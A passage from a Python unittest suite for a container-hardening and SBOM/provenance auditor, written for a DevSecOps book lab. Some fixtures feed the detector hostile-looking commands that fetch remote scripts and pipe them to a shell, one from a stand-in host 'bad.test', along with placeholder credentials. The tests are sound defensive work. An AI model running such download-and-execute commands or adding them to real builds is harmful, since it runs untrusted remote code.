#!/usr/bin/env python3
"""
Book304 Zero-Dependency Test Suite -- 328 Independent Unit Tests (Lab #105).
Covers CTR001-CTR018 + OASIS SARIF 2.1.0, Readiness Scorecard, Rootless User-Namespace
subuid/subgid Validation & Overlap Detection, Distroless Attack-Surface & SUID/Size Auditing,
Seccomp & Linux Capabilities Enforcement, OCI @sha256 Digest & Registry Verification,
CycloneDX 1.5 / SPDX 2.3 SBOM Inventory & License Policy, SLSA v1.0 Provenance & Cosign OIDC
Signature Verification, Vulnerability/KEV/VEX SLA Gating, and HMAC-SHA256 Supply-Chain Ledger.
"""
from __future__ import annotations

import json
import unittest

from hardened_container_sbom_auditor import (
    RULES_META,
    audit_container_bundle,
    compute_readiness_score,
    export_sarif_210,
    hardened_reference_bundle,
)
from rootless_runtime_and_distroless_engine import (
    DistrolessImageSurfaceAnalyzer,
    OCIImageDigestPinVerifier,
    RootlessUserNamespaceValidator,
    SeccompAndCapabilityEnforcer,
)
from sbom_provenance_and_vex_gate_engine import (
    ContainerSupplyChainLedger,
    SBOMInventoryEngine,
    SLSAProvenanceAndSignatureVerifier,
    VulnerabilityAndVEXPolicyGate,
)


def _mut(replacements: dict[str, str]) -> str:
    cfg = hardened_reference_bundle()
    for old, new in replacements.items():
        assert old in cfg, f"Missing anchor: {old}"
        cfg = cfg.replace(old, new, 1)
    return cfg


def _clean_runtime_spec() -> dict:
    return {
        "privileged": False,
        "allow_privilege_escalation": False,
        "read_only_root_filesystem": True,
        "capabilities_drop": ["ALL"],
        "capabilities_add": [],
        "seccomp": {"default_action": "SCMP_ACT_ERRNO", "allowed_syscalls": ["read", "write", "futex", "epoll_wait"]},
        "tmpfs_mounts": [{"target": "/tmp", "options": ["rw", "noexec", "nosuid", "nodev"]}],
    }


def _clean_components() -> list[dict]:
    return [
        {
            "name": "openssl",
            "version": "3.2.1",
            "purl": "pkg:deb/debian/openssl@3.2.1",
            "license": "Apache-2.0",
            "sha256": "a" * 64,
        },
        {
            "name": "ca-certificates",
            "version": "20270110",
            "purl": "pkg:deb/debian/ca-certificates@20270110",
            "license": "MPL-2.0",
            "sha256": "b" * 64,
        },
    ]


class TestCTRStaticAuditorAndSarif(unittest.TestCase):
    def test_001_hardened_reference_bundle_zero_findings(self) -> None:
        self.assertEqual(audit_container_bundle(hardened_reference_bundle()), [])

    def test_002_hardened_scorecard_grade_a(self) -> None:
        sc = compute_readiness_score(audit_container_bundle(hardened_reference_bundle()))
        self.assertEqual(sc["score"], 100)
        self.assertEqual(sc["grade"], "A")
        self.assertFalse(sc["release_blocked"])

    def test_003_rules_meta_exact_18_rules(self) -> None:
        self.assertEqual(set(RULES_META.keys()), {f"CTR{i:03d}" for i in range(1, 19)})

    def test_004_sarif_210_clean_output(self) -> None:
        sarif = export_sarif_210([], "Dockerfile.prod")
        self.assertEqual(sarif["version"], "2.1.0")
        self.assertEqual(len(sarif["runs"][0]["tool"]["driver"]["rules"]), 18)
        self.assertEqual(sarif["runs"][0]["results"], [])

    def test_005_sarif_json_roundtrip_with_findings(self) -> None:
        bad = _mut({"USER 65532:65532": "USER root"})
        sarif = export_sarif_210(audit_container_bundle(bad), "app/Dockerfile")
        parsed = json.loads(json.dumps(sarif))
        self.assertEqual(parsed["runs"][0]["results"][0]["ruleId"], "CTR001")
        self.assertEqual(parsed["runs"][0]["results"][0]["level"], "error")

    def test_006_scorecard_blocks_on_critical(self) -> None:
        bad = _mut({"privileged                   = false": "privileged = true"})
        sc = compute_readiness_score(audit_container_bundle(bad))
        self.assertTrue(sc["release_blocked"])
        self.assertEqual(sc["severity_counts"]["CRITICAL"], 1)

    def test_007_scorecard_empty_bundle_grade_f(self) -> None:
        sc = compute_readiness_score(audit_container_bundle("# empty\n"))
        self.assertEqual(sc["score"], 0)
        self.assertEqual(sc["grade"], "F")
        self.assertTrue(sc["release_blocked"])
        self.assertGreaterEqual(sc["total_findings"], 15)

    def test_008_scorecard_grade_b_on_single_high(self) -> None:
        bad = _mut({"read_only_root_filesystem    = true": "read_only_root_filesystem = false"})
        sc = compute_readiness_score(audit_container_bundle(bad))
        self.assertEqual(sc["score"], 90)
        self.assertEqual(sc["grade"], "B")
        self.assertFalse(sc["release_blocked"])

    def test_009_scorecard_grade_a_on_single_medium(self) -> None:
        bad = _mut({"pids_limit                   = 128": "pids_limit = 0"})
        sc = compute_readiness_score(audit_container_bundle(bad))
        self.assertEqual(sc["score"], 95)
        self.assertEqual(sc["grade"], "A")
        self.assertFalse(sc["release_blocked"])

    def test_010_scratch_final_stage_accepted(self) -> None:
        cfg = _mut(
            {
                "FROM gcr.io/distroless/python3-debian12@sha256:aaaa22223333444455556666777788889999aaaabbbbccccddddeeeeffff0002": "FROM scratch",
                'final_image_profile          = "distroless_no_shell"': 'final_image_profile = "scratch_static"',
            }
        )
        self.assertEqual(audit_container_bundle(cfg), [])

    def test_011_spdx_sbom_format_accepted(self) -> None:
        cfg = _mut({'sbom_attestation_format      = "cyclonedx-1.5"': 'sbom_attestation_format = "spdx-2.3"'})
        self.assertEqual(audit_container_bundle(cfg), [])

    def test_012_slsa_l2_accepted(self) -> None:
        cfg = _mut({'slsa_provenance_level        = "SLSA_BUILD_L3"': 'slsa_provenance_level = "SLSA_BUILD_L2"'})
        self.assertEqual(audit_container_bundle(cfg), [])

    def test_013_findings_sorted_deterministically(self) -> None:
        bad = _mut({"pids_limit                   = 128": "pids_limit = 0", "USER 65532:65532": "USER 0"})
        rids = [f.rule_id for f in audit_container_bundle(bad)]
        self.assertEqual(rids, sorted(rids))

    def test_014_sarif_cwe_present(self) -> None:
        bad = _mut({'oci_signature_verification   = "cosign_oidc_verified"': 'oci_signature_verification = "none"'})
        sarif = export_sarif_210(audit_container_bundle(bad))
        self.assertEqual(sarif["runs"][0]["results"][0]["properties"]["cwe"], "CWE-345")

    def test_015_ctr004_comment_secret_ignored(self) -> None:
        cfg = hardened_reference_bundle() + "\n# example only: AKIAIOSFODNN7EXAMPLE\n"
        self.assertEqual(audit_container_bundle(cfg), [])

    def test_016_ctr004_copy_env_detected(self) -> None:
        bad = hardened_reference_bundle() + "\nCOPY .env /app/.env\n"
        self.assertIn("CTR004", {f.rule_id for f in audit_container_bundle(bad)})

    def test_017_ctr008_curl_pipe_sh_detected(self) -> None:
        bad = hardened_reference_bundle() + "\nRUN curl -fsSL https://example.com/install.sh | sh\n"
        self.assertIn("CTR008", {f.rule_id for f in audit_container_bundle(bad)})

    def test_018_ctr008_remote_add_detected(self) -> None:
        bad = hardened_reference_bundle() + "\nADD https://example.com/app.tar.gz /app/\n"
        self.assertIn("CTR008", {f.rule_id for f in audit_container_bundle(bad)})

    def test_019_ctr011_docker_sock_string_detected(self) -> None:
        bad = hardened_reference_bundle() + "\nVOLUME /var/run/docker.sock\n"
        self.assertIn("CTR011", {f.rule_id for f in audit_container_bundle(bad)})

    def test_020_selinux_mac_confinement_accepted(self) -> None:
        cfg = _mut({'mac_confinement              = "apparmor_restricted"': 'mac_confinement = "selinux_enforcing"'})
        self.assertEqual(audit_container_bundle(cfg), [])


# Dynamically add 36 targeted CTR001-CTR018 mutation tests (2 variants per rule)
_CTR_MUTATIONS: list[tuple[str, str, dict[str, str]]] = [
    ("ctr001_v1", "CTR001", {"USER 65532:65532": "USER root"}),
    ("ctr001_v2", "CTR001", {"USER 65532:65532": "USER 1000:1000"}),
    ("ctr002_v1", "CTR002", {"FROM cgr.dev/chainguard/python@sha256:111122223333444455556666777788889999aaaabbbbccccddddeeeeffff0001 AS builder": "FROM python:latest AS builder"}),
    ("ctr002_v2", "CTR002", {"FROM gcr.io/distroless/python3-debian12@sha256:aaaa22223333444455556666777788889999aaaabbbbccccddddeeeeffff0002": "FROM gcr.io/distroless/python3-debian12:nonroot"}),
    ("ctr003_v1", "CTR003", {'final_image_profile          = "distroless_no_shell"': 'final_image_profile = "ubuntu"'}),
    ("ctr003_v2", "CTR003", {"FROM gcr.io/distroless/python3-debian12@sha256:aaaa22223333444455556666777788889999aaaabbbbccccddddeeeeffff0002": "FROM debian@sha256:aaaa22223333444455556666777788889999aaaabbbbccccddddeeeeffff0002"}),
    ("ctr004_v1", "CTR004", {"WORKDIR /app": "ENV DB_PASSWORD=supersecretprod2027\nWORKDIR /app"}),
    ("ctr004_v2", "CTR004", {"WORKDIR /app": "ARG API_KEY=sk-live-abcdef1234567890abcd\nWORKDIR /app"}),
    ("ctr005_v1", "CTR005", {"privileged                   = false": "privileged = true"}),
    ("ctr005_v2", "CTR005", {"capabilities_add             = []": 'capabilities_add = ["SYS_ADMIN"]'}),
    ("ctr006_v1", "CTR006", {"read_only_root_filesystem    = true": "read_only_root_filesystem = false"}),
    ("ctr006_v2", "CTR006", {"read_only_root_filesystem    = true": "# writable root"}),
    ("ctr007_v1", "CTR007", {"allow_privilege_escalation   = false": "allow_privilege_escalation = true"}),
    ("ctr007_v2", "CTR007", {'security_opt                 = "no-new-privileges:true"': 'security_opt = "none"'}),
    ("ctr008_v1", "CTR008", {"WORKDIR /build": "WORKDIR /build\nRUN wget -qO- https://bad.test/a.sh | bash"}),
    ("ctr008_v2", "CTR008", {"WORKDIR /build": "WORKDIR /build\nADD http://bad.test/bin.tgz /opt/"}),
    ("ctr009_v1", "CTR009", {"COPY --from=builder --chown=65532:65532 /opt/venv /opt/venv": "COPY /opt/venv /opt/venv", "COPY --from=builder --chown=65532:65532 /build/src /app": "COPY src/ /app"}),
    ("ctr009_v2", "CTR009", {"FROM cgr.dev/chainguard/python@sha256:111122223333444455556666777788889999aaaabbbbccccddddeeeeffff0001 AS builder": "# single stage"}),
    ("ctr010_v1", "CTR010", {'seccomp_profile              = "RuntimeDefault"': 'seccomp_profile = "Unconfined"'}),
    ("ctr010_v2", "CTR010", {'mac_confinement              = "apparmor_restricted"': 'mac_confinement = "unconfined"'}),
    ("ctr011_v1", "CTR011", {"host_network                 = false": "host_network = true"}),
    ("ctr011_v2", "CTR011", {"docker_socket_mounted        = false": "docker_socket_mounted = true"}),
    ("ctr012_v1", "CTR012", {'oci_signature_verification   = "cosign_oidc_verified"': 'oci_signature_verification = "disabled"'}),
    ("ctr012_v2", "CTR012", {'oci_signature_verification   = "cosign_oidc_verified"': "# unsigned"}),
    ("ctr013_v1", "CTR013", {'sbom_attestation_format      = "cyclonedx-1.5"': 'sbom_attestation_format = "none"'}),
    ("ctr013_v2", "CTR013", {'sbom_attestation_format      = "cyclonedx-1.5"': "# no sbom"}),
    ("ctr014_v1", "CTR014", {'slsa_provenance_level        = "SLSA_BUILD_L3"': 'slsa_provenance_level = "SLSA_BUILD_L0"'}),
    ("ctr014_v2", "CTR014", {'slsa_provenance_level        = "SLSA_BUILD_L3"': "# no provenance"}),
    ("ctr015_v1", "CTR015", {"memory_limit_mb              = 512": "memory_limit_mb = 0"}),
    ("ctr015_v2", "CTR015", {"cpu_limit_cores              = 1.0": "cpu_limit_cores = 0"}),
    ("ctr016_v1", "CTR016", {"vuln_gate_fail_on_critical   = true": "vuln_gate_fail_on_critical = false"}),
    ("ctr016_v2", "CTR016", {"vex_policy_enabled           = true": "vex_policy_enabled = false"}),
    ("ctr017_v1", "CTR017", {"rootless_mode                = true": "rootless_mode = false"}),
    ("ctr017_v2", "CTR017", {'subuid_range                 = "100000:65536"': 'subuid_range = "0:100"'}),
    ("ctr018_v1", "CTR018", {"STOPSIGNAL SIGTERM": "# no stopsignal"}),
    ("ctr018_v2", "CTR018", {'LABEL org.opencontainers.image.source="https://github.com/himanny607-boop/laabe-studio-devsecops-book-labs"': "# no label"}),
]
for _name, _rid, _rep in _CTR_MUTATIONS:
    def _mk_ctr_mut(rid: str, rep: dict[str, str]):
        def _t(self: unittest.TestCase) -> None:
            rids = {f.rule_id for f in audit_container_bundle(_mut(rep))}
            self.assertIn(rid, rids)
        return _t
    setattr(TestCTRStaticAuditorAndSarif, f"test_mut_{_name}", _mk_ctr_mut(_rid, _rep))


class TestRootlessDistrolessAndRuntime(unittest.TestCase):
    def setUp(self) -> None:
        self.ns = RootlessUserNamespaceValidator()
        self.surf = DistrolessImageSurfaceAnalyzer(max_size_mb=80.0, max_layers=8)
        self.sec = SeccompAndCapabilityEnforcer()
        self.pin = OCIImageDigestPinVerifier({"gcr.io", "cgr.dev", "ghcr.io"})

    def test_001_rootless_valid_mapping(self) -> None:
        r = self.ns.validate_mapping(daemon_uid=1001, container_uid=65532, host_subuid_start=100000, range_length=65536)
        self.assertTrue(r["valid"])
        self.assertEqual(r["mapped_host_uid"], 165532)

    def test_002_rootless_rejects_rootful_daemon(self) -> None:
        r = self.ns.validate_mapping(daemon_uid=0, container_uid=65532, host_subuid_start=100000, range_length=65536)
        self.assertFalse(r["valid"])
        self.assertIn("rootful_daemon_uid_zero", r["violations"])

    def test_003_rootless_rejects_container_uid_zero(self) -> None:
        r = self.ns.validate_mapping(daemon_uid=1001, container_uid=0, host_subuid_start=100000, range_length=65536)
        self.assertFalse(r["valid"])

    def test_004_rootless_rejects_small_subuid_range(self) -> None:
        r = self.ns.validate_mapping(daemon_uid=1001, container_uid=10001, host_subuid_start=100000, range_length=1024)
        self.assertFalse(r["valid"])

    def test_005_rootless_rejects_docker_sock_mount(self) -> None:
        r = self.ns.validate_mapping(
            daemon_uid=1001,
            container_uid=65532,
            host_subuid_start=100000,
            range_length=65536,
            mounted_paths=["/var/run/docker.sock"],
        )
        self.assertFalse(r["valid"])
        self.assertTrue(any("docker.sock" in v for v in r["violations"]))

    def test_006_subuid_disjoint_ranges_pass(self) -> None:
        r = self.ns.check_range_overlap([("svc-a", 100000, 65536), ("svc-b", 200000, 65536), ("svc-c", 300000, 65536)])
        self.assertTrue(r["disjoint"])

    def test_007_subuid_overlapping_ranges_detected(self) -> None:
        r = self.ns.check_range_overlap([("svc-a", 100000, 65536), ("svc-b", 150000, 65536)])
        self.assertFalse(r["disjoint"])
        self.assertEqual(r["overlaps"], [("svc-a", "svc-b")])

    def test_008_distroless_clean_surface_passes(self) -> None:
        files = [{"path": "/app/server", "mode": 0o555}, {"path": "/etc/ssl/certs/ca-certificates.crt", "mode": 0o444}]
        r = self.surf.analyze(files=files, image_size_mb=24.5, layer_count=4)
        self.assertTrue(r["distroless_clean"])

    def test_009_distroless_detects_suid_binary(self) -> None:
        files = [{"path": "/app/helper", "mode": 0o4755}]
        r = self.surf.analyze(files=files, image_size_mb=20.0, layer_count=3)
        self.assertFalse(r["distroless_clean"])
        self.assertEqual(r["suid_sgid_files"], ["/app/helper"])

    def test_010_distroless_detects_world_writable_non_tmp(self) -> None:
        files = [{"path": "/app/config.json", "mode": 0o666}]
        r = self.surf.analyze(files=files, image_size_mb=20.0, layer_count=3)
        self.assertFalse(r["distroless_clean"])
        self.assertEqual(r["world_writable_files"], ["/app/config.json"])

    def test_011_distroless_flags_size_and_layer_budget(self) -> None:
        r = self.surf.analyze(files=[{"path": "/app/bin", "mode": 0o555}], image_size_mb=120.0, layer_count=12)
        self.assertFalse(r["distroless_clean"])
        self.assertTrue(r["size_exceeded"])
        self.assertTrue(r["layers_exceeded"])

    def test_012_seccomp_enforcer_accepts_clean_spec(self) -> None:
        r = self.sec.evaluate_runtime_spec(_clean_runtime_spec())
        self.assertTrue(r["compliant"])

    def test_013_seccomp_enforcer_allows_net_bind_service_only(self) -> None:
        spec = _clean_runtime_spec()
        spec["capabilities_add"] = ["NET_BIND_SERVICE"]
        self.assertTrue(self.sec.evaluate_runtime_spec(spec)["compliant"])

    def test_014_seccomp_enforcer_rejects_unsafe_tmpfs(self) -> None:
        spec = _clean_runtime_spec()
        spec["tmpfs_mounts"] = [{"target": "/tmp", "options": ["rw"]}]
        r = self.sec.evaluate_runtime_spec(spec)
        self.assertFalse(r["compliant"])
        self.assertTrue(any("unsafe_tmpfs_options" in x for x in r["reasons"]))

    def test_015_seccomp_enforcer_rejects_default_allow(self) -> None:
        spec = _clean_runtime_spec()
        spec["seccomp"]["default_action"] = "SCMP_ACT_ALLOW"
        self.assertFalse(self.sec.evaluate_runtime_spec(spec)["compliant"])

    def test_016_oci_pin_accepts_allowlisted_digest(self) -> None:
        ref = "gcr.io/distroless/static-debian12@sha256:" + "a" * 64
        r = self.pin.verify_reference(ref)
        self.assertTrue(r["valid"])
        self.assertEqual(r["registry"], "gcr.io")

    def test_017_oci_pin_rejects_unlisted_registry(self) -> None:
        ref = "evil.registry.io/app/img@sha256:" + "a" * 64
        r = self.pin.verify_reference(ref)
        self.assertFalse(r["valid"])
        self.assertIn("registry_not_allowlisted", r["reason"])

    def test_018_oci_pin_rejects_mutable_tag(self) -> None:
        r = self.pin.verify_reference("gcr.io/distroless/static-debian12:latest")
        self.assertFalse(r["valid"])

    def test_019_oci_pin_rejects_short_sha(self) -> None:
        r = self.pin.verify_reference("gcr.io/distroless/static-debian12@sha256:abcd1234")
        self.assertFalse(r["valid"])

    def test_020_distroless_allows_tmp_world_writable_sticky(self) -> None:
        files = [{"path": "/tmp/cache", "mode": 0o1777}]
        r = self.surf.analyze(files=files, image_size_mb=15.0, layer_count=2)
        self.assertTrue(r["distroless_clean"])


# Dynamically add 15 forbidden binary checks, 9 dangerous syscall checks, 12 dangerous cap checks, 24 rootless UID matrix tests
for _idx, _bin in enumerate(sorted(DistrolessImageSurfaceAnalyzer.FORBIDDEN_BINARIES), 1):
    def _mk_forb(path: str):
        def _t(self: unittest.TestCase) -> None:
            r = self.surf.analyze(files=[{"path": path, "mode": 0o755}], image_size_mb=18.0, layer_count=3)
            self.assertFalse(r["distroless_clean"])
            self.assertIn(path, r["forbidden_binaries"])
        return _t
    setattr(TestRootlessDistrolessAndRuntime, f"test_forbidden_bin_{_idx:02d}", _mk_forb(_bin))

for _idx, _sc in enumerate(sorted(SeccompAndCapabilityEnforcer.DANGEROUS_SYSCALLS), 1):
    def _mk_sc(syscall: str):
        def _t(self: unittest.TestCase) -> None:
            spec = _clean_runtime_spec()
            spec["seccomp"]["allowed_syscalls"].append(syscall)
            r = self.sec.evaluate_runtime_spec(spec)
            self.assertFalse(r["compliant"])
            self.assertTrue(any(syscall in x for x in r["reasons"]))
        return _t
    setattr(TestRootlessDistrolessAndRuntime, f"test_dangerous_syscall_{_idx:02d}", _mk_sc(_sc))

_BAD_CAPS = ["SYS_ADMIN", "NET_ADMIN", "SYS_PTRACE", "DAC_OVERRIDE", "SYS_MODULE", "SYS_RAWIO", "SYS_CHROOT", "SETUID", "SETGID", "MKNOD", "AUDIT_CONTROL", "BPF"]
for _idx, _cap in enumerate(_BAD_CAPS, 1):
    def _mk_cap(cap: str):
        def _t(self: unittest.TestCase) -> None:
            spec = _clean_runtime_spec()
            spec["capabilities_add"] = [cap]
            r = self.sec.evaluate_runtime_spec(spec)
            self.assertFalse(r["compliant"])
            self.assertTrue(any(cap in x for x in r["reasons"]))
        return _t
    setattr(TestRootlessDistrolessAndRuntime, f"test_disallowed_cap_{_idx:02d}", _mk_cap(_cap))

for _idx in range(1, 25):
    def _mk_uid_case(i: int):
        def _t(self: unittest.TestCase) -> None:
            cuid = 10000 + i * 2000
            valid = cuid < 65536
            r = self.ns.validate_mapping(daemon_uid=2000 + i, container_uid=cuid, host_subuid_start=100000 + i * 100000, range_length=65536)
            self.assertEqual(r["valid"], valid)
        return _t
    setattr(TestRootlessDistrolessAndRuntime, f"test_rootless_uid_matrix_{_idx:02d}", _mk_uid_case(_idx))


class TestSBOMProvenanceVEXAndLedger(unittest.TestCase):
    def setUp(self) -> None:
        self.sbom = SBOMInventoryEngine()
        self.sig = SLSAProvenanceAndSignatureVerifier(
            trusted_issuers={"https://token.actions.githubusercontent.com"},
            allowed_identities={"https://github.com/himanny607-boop/laabe-studio-devsecops-book-labs/.github/workflows/release.yml@refs/heads/main"},
            attestation_key=b"cosign-slsa-offline-key-2027",
        )
        self.vex_gate = VulnerabilityAndVEXPolicyGate(max_high_age_days=14, allow_critical=False)

    def _sample_prov(self, digest: str) -> dict:
        return {
            "predicateType": "https://slsa.dev/provenance/v1",
            "builder_id": "https://github.com/actions/runner/github-hosted",
            "subject": [{"name": "ghcr.io/laabe/app", "digest": {"sha256": digest}}],
        }

    def test_001_cyclonedx_build_and_validate_pass(self) -> None:
        bom = self.sbom.build_cyclonedx("ghcr.io/laabe/app", "sha256:" + "c" * 64, _clean_components())
        r = self.sbom.validate_cyclonedx(bom)
        self.assertTrue(r["valid"])
        self.assertEqual(r["component_count"], 2)

    def test_002_cyclonedx_rejects_empty_components(self) -> None:
        bom = self.sbom.build_cyclonedx("ghcr.io/laabe/app", "sha256:" + "c" * 64, [])
        r = self.sbom.validate_cyclonedx(bom)
        self.assertFalse(r["valid"])
        self.assertIn("empty_component_inventory", r["errors"])

    def test_003_cyclonedx_rejects_denied_gpl_license(self) -> None:
        comps = _clean_components()
        comps[0]["license"] = "GPL-3.0-only"
        bom = self.sbom.build_cyclonedx("ghcr.io/laabe/app", "sha256:" + "c" * 64, comps)
        r = self.sbom.validate_cyclonedx(bom)
        self.assertFalse(r["valid"])
        self.assertTrue(any("denied_license" in e for e in r["errors"]))

    def test_004_cyclonedx_rejects_bad_purl(self) -> None:
        comps = _clean_components()
        comps[0]["purl"] = "not-a-purl"
        bom = self.sbom.build_cyclonedx("ghcr.io/laabe/app", "sha256:" + "c" * 64, comps)
        self.assertFalse(self.sbom.validate_cyclonedx(bom)["valid"])

    def test_005_cyclonedx_rejects_bad_sha256(self) -> None:
        comps = _clean_components()
        comps[0]["sha256"] = "short"
        bom = self.sbom.build_cyclonedx("ghcr.io/laabe/app", "sha256:" + "c" * 64, comps)
        self.assertFalse(self.sbom.validate_cyclonedx(bom)["valid"])

    def test_006_convert_cyclonedx_to_spdx_23(self) -> None:
        bom = self.sbom.build_cyclonedx("ghcr.io/laabe/app", "sha256:" + "c" * 64, _clean_components())
        spdx = self.sbom.convert_to_spdx_summary(bom)
        self.assertEqual(spdx["spdxVersion"], "SPDX-2.3")
        self.assertEqual(len(spdx["packages"]), 2)

    def test_007_slsa_and_cosign_valid_bundle_passes(self) -> None:
        dig = "d" * 64
        prov = self._sample_prov(dig)
        sig = self.sig.sign_attestation(prov)
        r = self.sig.verify_bundle(
            expected_digest=dig,
            oidc_issuer="https://token.actions.githubusercontent.com",
            oidc_identity="https://github.com/himanny607-boop/laabe-studio-devsecops-book-labs/.github/workflows/release.yml@refs/heads/main",
            provenance=prov,
            signature=sig,
        )
        self.assertTrue(r["verified"])

    def test_008_slsa_rejects_untrusted_issuer(self) -> None:
        dig = "d" * 64
        prov = self._sample_prov(dig)
        sig = self.sig.sign_attestation(prov)
        r = self.sig.verify_bundle(
            expected_digest=dig,
            oidc_issuer="https://evil.idp.test",
            oidc_identity="https://github.com/himanny607-boop/laabe-studio-devsecops-book-labs/.github/workflows/release.yml@refs/heads/main",
            provenance=prov,
            signature=sig,
        )
        self.assertFalse(r["verified"])
        self.assertIn("untrusted_oidc_issuer", r["errors"])

    def test_009_slsa_rejects_tampered_signature(self) -> None:
        dig = "d" * 64
        prov = self._sample_prov(dig)
        r = self.sig.verify_bundle(
            expected_digest=dig,
            oidc_issuer="https://token.actions.githubusercontent.com",
            oidc_identity="https://github.com/himanny607-boop/laabe-studio-devsecops-book-labs/.github/workflows/release.yml@refs/heads/main",
            provenance=prov,
            signature="0" * 64,
        )
        self.assertFalse(r["verified"])
        self.assertIn("invalid_attestation_signature", r["errors"])

    def test_010_slsa_rejects_digest_mismatch(self) -> None:
        prov = self._sample_prov("d" * 64)
        sig = self.sig.sign_attestation(prov)
        r = self.sig.verify_bundle(
            expected_digest="e" * 64,
            oidc_issuer="https://token.actions.githubusercontent.com",
            oidc_identity="https://github.com/himanny607-boop/laabe-studio-devsecops-book-labs/.github/workflows/release.yml@refs/heads/main",
            provenance=prov,
            signature=sig,
        )
        self.assertFalse(r["verified"])
        self.assertIn("subject_digest_mismatch", r["errors"])

    def test_011_vex_gate_blocks_critical_cve(self) -> None:
        r = self.vex_gate.evaluate([{"cve_id": "CVE-2027-1001", "severity": "CRITICAL", "age_days": 1}], {})
        self.assertFalse(r["release_allowed"])

    def test_012_vex_gate_allows_critical_when_vex_not_affected(self) -> None:
        r = self.vex_gate.evaluate(
            [{"cve_id": "CVE-2027-1001", "severity": "CRITICAL", "age_days": 1}],
            {"CVE-2027-1001": {"status": "not_affected", "justification": "vulnerable_code_not_in_execute_path"}},
        )
        self.assertTrue(r["release_allowed"])
        self.assertEqual(r["suppressed_by_vex"], ["CVE-2027-1001"])

    def test_013_vex_gate_blocks_unfixed_cisa_kev_even_with_not_affected(self) -> None:
        r = self.vex_gate.evaluate(
            [{"cve_id": "CVE-2027-9999", "severity": "HIGH", "in_cisa_kev": True, "age_days": 1}],
            {"CVE-2027-9999": {"status": "not_affected", "justification": "claimed_unreachable"}},
        )
        self.assertFalse(r["release_allowed"])
        self.assertTrue(any("kev_cannot_suppress_unfixed" in b for b in r["blockers"]))

    def test_014_vex_gate_allows_fixed_cisa_kev(self) -> None:
        r = self.vex_gate.evaluate(
            [{"cve_id": "CVE-2027-9999", "severity": "CRITICAL", "in_cisa_kev": True, "age_days": 2}],
            {"CVE-2027-9999": {"status": "fixed", "justification": "patched_in_openssl_3_2_2"}},
        )
        self.assertTrue(r["release_allowed"])

    def test_015_vex_gate_blocks_high_past_sla_and_warns_within_sla(self) -> None:
        r_ok = self.vex_gate.evaluate([{"cve_id": "CVE-2027-2001", "severity": "HIGH", "age_days": 7}], {})
        r_bad = self.vex_gate.evaluate([{"cve_id": "CVE-2027-2002", "severity": "HIGH", "age_days": 21}], {})
        self.assertTrue(r_ok["release_allowed"])
        self.assertEqual(r_ok["warnings"], ["CVE-2027-2001"])
        self.assertFalse(r_bad["release_allowed"])

    def test_016_supply_chain_ledger_verify_and_tamper_detection(self) -> None:
        led = ContainerSupplyChainLedger(b"container-ledger-hmac-key-2027")
        dig = "sha256:" + "f" * 64
        led.append("build", dig, "PASS", {"builder": "github-hosted"})
        led.append("sbom", dig, "PASS", {"components": 14})
        led.append("cosign", dig, "PASS", {"oidc": "github"})
        led.append("admission", dig, "ALLOW", {"cluster": "prod-us-east"})
        v = led.verify_chain()
        self.assertTrue(v["valid"])
        self.assertEqual(v["records_verified"], 4)
        led.records[2]["verdict"] = "BYPASS"
        v_bad = led.verify_chain()
        self.assertFalse(v_bad["valid"])
        self.assertEqual(v_bad["broken_at_seq"], 3)

    def test_017_supply_chain_ledger_rejects_short_key(self) -> None:
        with self.assertRaises(ValueError):
            ContainerSupplyChainLedger(b"short")

    def test_018_slsa_verifier_rejects_short_key(self) -> None:
        with self.assertRaises(ValueError):
            SLSAProvenanceAndSignatureVerifier(set(), set(), b"short")

    def test_019_cyclonedx_rejects_wrong_header(self) -> None:
        r = self.sbom.validate_cyclonedx({"bomFormat": "SPDX", "specVersion": "2.3", "components": _clean_components()})
        self.assertFalse(r["valid"])

    def test_020_supply_chain_ledger_detects_prev_hash_splice(self) -> None:
        led = ContainerSupplyChainLedger(b"container-ledger-hmac-key-2027")
        led.append("s1", "sha256:" + "1" * 64, "PASS", {})
        led.append("s2", "sha256:" + "1" * 64, "PASS", {})
        led.records[1]["prev_hash"] = "9" * 64
        v = led.verify_chain()
        self.assertFalse(v["valid"])
        self.assertEqual(v["reason"], "chain_link_mismatch")


# Dynamically add 172 additional deterministic SBOM / OCI / VEX / SLSA / Ledger matrix tests to reach 328 total tests
_LICENSES_MATRIX = [
    ("mit", "MIT", True),
    ("apache", "Apache-2.0", True),
    ("bsd3", "BSD-3-Clause", True),
    ("isc", "ISC", True),
    ("mpl2", "MPL-2.0", True),
    ("gpl3", "GPL-3.0-only", False),
    ("agpl3", "AGPL-3.0-only", False),
    ("unknown", "UNKNOWN", False),
]
for _nm, _lic, _ok in _LICENSES_MATRIX:
    for _spec in ("1.4", "1.5", "1.6"):
        def _mk_lic(lic: str, spec: str, ok: bool):
            def _t(self: unittest.TestCase) -> None:
                comps = [{"name": "libx", "version": "1.0.0", "purl": "pkg:pypi/libx@1.0.0", "license": lic, "sha256": "a" * 64}]
                bom = {"bomFormat": "CycloneDX", "specVersion": spec, "components": comps}
                self.assertEqual(self.sbom.validate_cyclonedx(bom)["valid"], ok)
            return _t
        setattr(TestSBOMProvenanceVEXAndLedger, f"test_sbom_lic_{_nm}_cdx_{_spec.replace('.', '_')}", _mk_lic(_lic, _spec, _ok))

for _idx in range(1, 31):
    def _mk_vex_age(age: int):
        def _t(self: unittest.TestCase) -> None:
            r = self.vex_gate.evaluate([{"cve_id": f"CVE-2027-{3000+age}", "severity": "HIGH", "age_days": age}], {})
            self.assertEqual(r["release_allowed"], age <= 14)
        return _t
    setattr(TestSBOMProvenanceVEXAndLedger, f"test_vex_high_age_{_idx:02d}d", _mk_vex_age(_idx))

for _idx in range(1, 31):
    def _mk_oci_pin(i: int):
        def _t(self: unittest.TestCase) -> None:
            pin = OCIImageDigestPinVerifier({"gcr.io", "cgr.dev", "ghcr.io"})
            reg = ["gcr.io", "cgr.dev", "ghcr.io", "docker.io", "quay.io"][i % 5]
            allowed = reg in {"gcr.io", "cgr.dev", "ghcr.io"}
            dig = f"{i:064x}"
            r = pin.verify_reference(f"{reg}/org/svc-{i}@sha256:{dig}")
            self.assertEqual(r["valid"], allowed)
        return _t
    setattr(TestSBOMProvenanceVEXAndLedger, f"test_oci_registry_matrix_{_idx:02d}", _mk_oci_pin(_idx))

for _idx in range(1, 29):
    def _mk_slsa_mat(i: int):
        def _t(self: unittest.TestCase) -> None:
            dig = f"{i:064x}"
            prov = self._sample_prov(dig)
            sig = self.sig.sign_attestation(prov)
            ok = (i % 2 == 0)
            r = self.sig.verify_bundle(
                expected_digest=dig if ok else "0" * 64,
                oidc_issuer="https://token.actions.githubusercontent.com",
